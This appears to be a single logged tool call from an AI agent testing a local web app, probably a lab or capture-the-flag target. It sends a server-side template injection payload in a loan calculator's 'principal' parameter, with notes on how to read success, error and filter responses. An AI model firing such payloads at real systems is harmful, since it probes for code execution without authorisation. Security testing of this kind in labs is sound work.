# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; if 200+'49' then from-import syntax works with missing var (no error); if 500 then template has extends causing import error OR syntax unsupported; if 400 forbidden then some char in payload triggers filter","directly_call_identifier":"from_import_login_template_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%from 'login' import x%}{%print(7*7)}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

